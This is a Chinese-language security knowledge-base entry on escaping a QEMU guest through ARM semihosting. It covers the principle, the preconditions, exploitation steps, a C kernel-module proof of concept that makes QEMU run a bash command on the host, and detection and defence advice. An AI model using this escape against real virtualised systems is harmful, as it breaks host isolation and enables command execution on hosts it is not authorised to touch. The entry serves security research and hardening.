---
id: binary-pwn-sandbox-escape-qemu-semihosting-svc-host-command
title: QEMU Semihosting 逃逸：guest 内核模块执行 SVC
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: qemu-semihosting-svc-system-host-exec
aliases:
- QEMU Semihosting
- SVC 0x123456
- SEMIHOSTING_SYS_SYSTEM
- ARM semihosting 逃逸
- 半主机
- 从 guest 内核到宿主
tags:
- qemu
- semihosting
- arm
- kernel-module
- sandbox-escape
- trust-boundary
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V728
  verified_at: '2026-11-14T05:27:25+08:00'
  notes: '已对照原文 wee II 核对：SVC #0x123456 + SEMIHOSTING_SYS_SYSTEM(0x12) + smh_system_block_t 命令块、naked 函数与 mod_init 调用与原文代码一致；ATF/OP-TEE 仅 -bios 依赖 semihosting 的来源描述与原文一致；AArch64 HLT 为通用补充。原文未标记版本。PoC 未独立执行'
---

## 一句话结论

当 QEMU 启用了 ARM Semihosting（常见于只给 `-bios` 让固件动态加载后续镜像的机器），guest 内（包括内核模块）执行 `SVC #0x123456` 并传入 `SEMIHOSTING_SYS_SYSTEM (0x12)` 与命令块，即可让 QEMU 在**宿主进程**中执行 `system(command)`；用一个小内核模块把 `bash -c '...'` 交给 semihosting，就能从 guest 内核直接逃逸到宿主机执行命令。

## 原理

- **Semihosting 是调试/半主机接口**：ARM 的 semihosting 允许 guest 通过 `SVC`（ARMv7）/`HLT`（AArch64）陷入到调试器/模拟器，由宿主代为完成文件 I/O、控制台输出、`SYS_SYSTEM` 等操作。QEMU 实现了该接口，并可在机器/命令行中开启。
- **为什么会在生产/CTF 中开启**：OP-TEE/ATF 类环境经常只指定 `-bios bl1.bin`，由固件通过 semihosting 动态加载 OP-TEE OS/其他镜像；阅读 `arm-trusted-firmware` 代码可确认这种加载方式依赖 QEMU semihosting。因此只要机器启用了 semihosting，guest 的任何特权代码都能调用它。
- **调用约定**：`SYS_SYSTEM (0x12)` 接受一个包含 `char *command_line; size_t command_length;` 的块地址；QEMU 读到后用宿主 libc `system()`（或等价实现）执行命令。`SVC #0x123456` 是 QEMU 识别的 semihosting 陷入立即数。
- **逃逸含义**：命令在 QEMU 宿主进程权限下执行，不受 guest 内核/用户态隔离限制；即使在 guest 内核里，也只是调用一个“被暴露的宿主服务”，无需 guest 内核漏洞。
- **前提**：QEMU 构建时带 semihosting 支持且运行时未关闭；guest 能加载/执行内核模块或有等价的内核代码执行；命令块地址需为 guest 可访问内存（模块里的静态字符串即可）。

## 触发条件

- QEMU 以 `-semihosting`、`-semihosting-config enable=on` 或机器默认开启 semihosting（如部分 ARM 虚拟平台/OP-TEE 环境）。
- 攻击者能在 guest 内执行内核态代码（内核模块、CTF 里的任意内核写/ROP）或有其他能发 `SVC` 的特权入口。
- QEMU 宿主进程有权限执行目标命令（读取宿主文件/flag/反弹 shell）。
- 目标架构与 SVC/HLT 立即数匹配（ARM32 用 `SVC #0x123456`，AArch64 用 `HLT #0xF000` 系列语义）。

## 利用步骤

1. 确认 QEMU 启动参数/设备树/固件行为是否启用 semihosting（`-semihosting`、`-semihosting-config`，或 ATF 动态加载行为）。
2. 编写内核模块（或在已有内核代码执行原语中）声明 naked 函数执行 `SVC #0x123456`，构造 `smh_system_block_t { char *command_line; size_t command_length; }`。
3. 以 `SEMIHOSTING_SYS_SYSTEM (0x12)` 调用，命令写 `bash -c '<命令>'`；模块初始化时触发。
4. 加载模块/触发内核代码，命令在宿主 qemu 进程执行；通过输出/副作用验证（如写宿主 `/tmp`、读取宿主 flag）。
5. 若被禁用，检查是否能通过固件/启动参数重新开启，或转向其他 virtio 设备漏洞。

## PoC

```c
#include <linux/module.h>
#include <linux/kernel.h>

__attribute__((naked)) long semihosting_call(unsigned long operation, uintptr_t block) {
    asm volatile("SVC #0x123456\n"
                 "BX LR\n");
}

#define SEMIHOSTING_SYS_SYSTEM 0x12
typedef struct { char *command_line; size_t command_length; } smh_system_block_t;

static int __init mod_init(void) {
    char cmd[] = "bash -c 'echo hello > /tmp/host_semihosting_poc'";
    smh_system_block_t blk = { cmd, sizeof(cmd) - 1 };
    semihosting_call(SEMIHOSTING_SYS_SYSTEM, (uintptr_t)&blk);
    return 0;
}
static void __exit mod_exit(void) {}
module_init(mod_init);
module_exit(mod_exit);
MODULE_LICENSE("GPL");
```

说明：结构复现的通用 payload，命令与架构陷入指令按目标调整；仅用于授权测试，不执行。

## 变体与关联

- 变体：`SYS_OPEN/SYS_READ/SYS_WRITE` 可直接读写宿主文件；`SYS_SYSTEM` 只是最直接的一条。
- 变体：AArch64 使用 `HLT` 编码的 semihosting 调用；不同 QEMU 版本的实现与开关参数略有差异。
- 变体：无法启用 semihosting 时，可审计 QEMU 设备模型的其他漏洞（NIC/PCI/MMIO 越界）完成逃逸。
- 关联：[[binary-pwn-sandbox-escape-qemu-pci-mmio-oob-function-pointer-escape]]（自定义 QEMU PCI 设备越界 → 宿主函数指针劫持）；[[binary-pwn-sandbox-escape-bhyve-e82545-udp-tso-checksum-oob-stack-rop]]（另一虚拟化组件逃逸）。
- 边界：QEMU 未编译 semihosting、运行时关闭、或 SVC 立即数不被识别时失效；部分环境限制 semihosting 只允许文件 I/O。

## 检测与防御

- **关闭不需要的接口**：生产 QEMU 不要启用 semihosting（不加 `-semihosting`，检查机器默认与固件依赖）；必须使用时限制可用的 semihosting 调用白名单。
- **最小权限**：以低权限用户/沙箱运行 QEMU，限制其文件系统与网络访问；不要把宿主敏感文件挂进 qemu 可达路径。
- **检测**：guest 触发 `SVC #0x123456`/`HLT` semihosting 的异常日志；宿主 qemu 进程派生 shell/执行命令、访问非预期文件的行为。
- **审计**：检查 ATF/OP-TEE 等固件是否依赖 semihosting 加载镜像，评估能否改为直接加载并关闭半主机。
